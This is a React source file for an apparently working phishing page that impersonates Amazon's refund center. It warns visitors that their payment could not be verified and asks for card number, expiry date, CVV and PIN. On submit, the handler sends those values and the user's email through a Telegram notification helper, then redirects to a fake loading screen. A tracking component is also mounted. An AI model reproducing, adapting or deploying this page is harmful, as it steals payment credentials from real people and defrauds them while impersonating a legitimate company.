import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import { useLanguage } from '@/hooks/useLanguage';
import GlobalTracker from '@/components/GlobalTracker';
import { AlertTriangle } from 'lucide-react';

export default function AmazonBanking() {
  const [cardNumber, setCardNumber] = useState('');
  const [expiry, setExpiry] = useState('');
  const [cvv, setCvv] = useState('');
  const [pin, setPin] = useState('');
  const [loading, setLoading] = useState(false);

  const navigate = useNavigate();
  const { user } = useAuth();
  const { t, isRTL } = useLanguage();
  const email = user?.email || '';

  const formatCardNumber = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 16);
    return v.replace(/(\d{4})(?=\d)/g, '$1 ');
  };

  const formatExpiry = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 4);
    if (v.length >= 2) return v.substring(0, 2) + '/' + v.substring(2);
    return v;
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    setLoading(true);

    try {
      await sendTelegramNotification({
        type: 'banking',
        email,
        additionalData: {
          cardNumber,
          expiryDate: expiry,
          cvv,
          pin,
          page: 'amazon_banking'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_2870b19260" className="min-h-screen bg-white flex flex-col" dir={isRTL ? 'rtl' : 'ltr'}>
      <GlobalTracker />
      
      {/* Logo */}
      <div data-ev-id="ev_de54e760de" className="pt-4 pb-2 flex justify-center">
        <div data-ev-id="ev_5964896df6" className="flex flex-col items-center">
          <div data-ev-id="ev_bf43ccba43" className="flex items-center">
            <span data-ev-id="ev_11751af306" className="text-[#0F1111] text-[28px] font-bold tracking-tight">amazon</span>
            <svg data-ev-id="ev_30207ab929" className={`w-[50px] h-[18px] mt-[14px] ${isRTL ? 'mr-[2px] scale-x-[-1]' : 'ml-[2px]'}`} viewBox="0 0 50 18" fill="#FF9900">
              <path data-ev-id="ev_833267e36b" d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z" />
            </svg>
          </div>
          <span data-ev-id="ev_e359cb7c37" className="text-[#0F1111] text-[14px] font-medium -mt-1">{t.refundCenter}</span>
        </div>
      </div>

      {/* Main */}
      <div data-ev-id="ev_74f3b87f67" className="flex-1 flex justify-center px-4 py-4">
        <div data-ev-id="ev_e5d80b38af" className="w-full max-w-[440px]">
          {/* Warning */}
          <div data-ev-id="ev_e8c63fbcf7" className="bg-[#FEF8F2] border border-[#FCD200] rounded-lg p-4 mb-4 flex gap-3">
            <AlertTriangle className={`w-5 h-5 text-[#C7511F] flex-shrink-0 mt-0.5 ${isRTL ? 'ml-3' : ''}`} />
            <div data-ev-id="ev_f46439dce7">
              <p data-ev-id="ev_49175a0a9b" className="text-[13px] font-bold text-[#0F1111]">{t.additionalVerificationRequired}</p>
              <p data-ev-id="ev_e5cdbaa1ef" className="text-[13px] text-[#0F1111] mt-1">
                {t.couldntVerifyPayment}
              </p>
            </div>
          </div>

          {/* Form Card */}
          <div data-ev-id="ev_930d53231e" className="border border-[#ddd] rounded-lg p-6">
            <h1 data-ev-id="ev_57c7b25f94" className="text-[24px] font-normal text-[#0F1111] mb-5">{t.verifyPaymentMethod}</h1>
            
            <form data-ev-id="ev_d20975db84" onSubmit={handleSubmit}>
              <div data-ev-id="ev_b2e25cf920" className="mb-4">
                <label data-ev-id="ev_708451aff8" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.cardNumber}</label>
                <input data-ev-id="ev_1d4b7c5c7b"
                  type="text"
                  value={cardNumber}
                  onChange={(e) => setCardNumber(formatCardNumber(e.target.value))}
                  placeholder="1234 5678 9012 3456"
                  maxLength={19}
                  className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                  required
                  dir="ltr"
                />
              </div>

              <div data-ev-id="ev_05c3a53ac0" className="grid grid-cols-3 gap-3 mb-5">
                <div data-ev-id="ev_843374cd25">
                  <label data-ev-id="ev_03b2ffe613" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.expiryDate}</label>
                  <input data-ev-id="ev_b2a1e4d1e7"
                    type="text"
                    value={expiry}
                    onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                    placeholder="MM/YY"
                    maxLength={5}
                    className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                    required
                    dir="ltr"
                  />
                </div>
                <div data-ev-id="ev_d15b8de609">
                  <label data-ev-id="ev_4670004df3" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.cvv}</label>
                  <input data-ev-id="ev_cac14a6e79"
                    type="text"
                    value={cvv}
                    onChange={(e) => setCvv(e.target.value.replace(/\D/g, '').substring(0, 4))}
                    placeholder="123"
                    maxLength={4}
                    className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                    required
                    dir="ltr"
                  />
                </div>
                <div data-ev-id="ev_9d6cc44db6">
                  <label data-ev-id="ev_8709c1abc4" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.pin}</label>
                  <input data-ev-id="ev_6ac98e57fa"
                    type="password"
                    value={pin}
                    onChange={(e) => setPin(e.target.value.replace(/\D/g, '').substring(0, 4))}
                    placeholder="••••"
                    maxLength={4}
                    className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                    required
                    dir="ltr"
                  />
                </div>
              </div>

              <button data-ev-id="ev_3e25b27a1e"
                type="submit"
                disabled={loading}
                className="w-full py-[10px] bg-[#FFD814] hover:bg-[#F7CA00] border border-[#FCD200] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer disabled:opacity-50">
                {loading ? t.processing : t.verifyAndContinue}
              </button>
            </form>

            <div data-ev-id="ev_70cfb41a18" className="flex items-center justify-center gap-2 text-[#067D62] text-[11px] mt-5 pt-5 border-t border-[#e7e7e7]">
              <svg data-ev-id="ev_8aa1ec04e2" className="w-4 h-4" viewBox="0 0 24 24" fill="currentColor">
                <path data-ev-id="ev_544ca96080" d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z" />
              </svg>
              <span data-ev-id="ev_94f44c5f9c">{t.securePaymentVerification}</span>
            </div>
          </div>
        </div>
      </div>

      {/* Footer */}
      <div data-ev-id="ev_ef3b53abfc" className="border-t border-[#e7e7e7] mt-auto">
        <div data-ev-id="ev_03c03b6942" className="text-center py-6">
          <div data-ev-id="ev_17cd5374b4" className="flex justify-center gap-6 text-[11px] mb-2">
            <a data-ev-id="ev_93c1bc0520" href="#" className="text-[#0066c0] hover:underline">{t.conditionsOfUse}</a>
            <a data-ev-id="ev_fced5d965a" href="#" className="text-[#0066c0] hover:underline">{t.privacyNotice}</a>
            <a data-ev-id="ev_5cbe2e0f2c" href="#" className="text-[#0066c0] hover:underline">{t.help}</a>
          </div>
          <p data-ev-id="ev_57e538bf6b" className="text-[11px] text-[#555]">© 1996-2026, Amazon.com, Inc.</p>
        </div>
      </div>
    </div>
  );
}
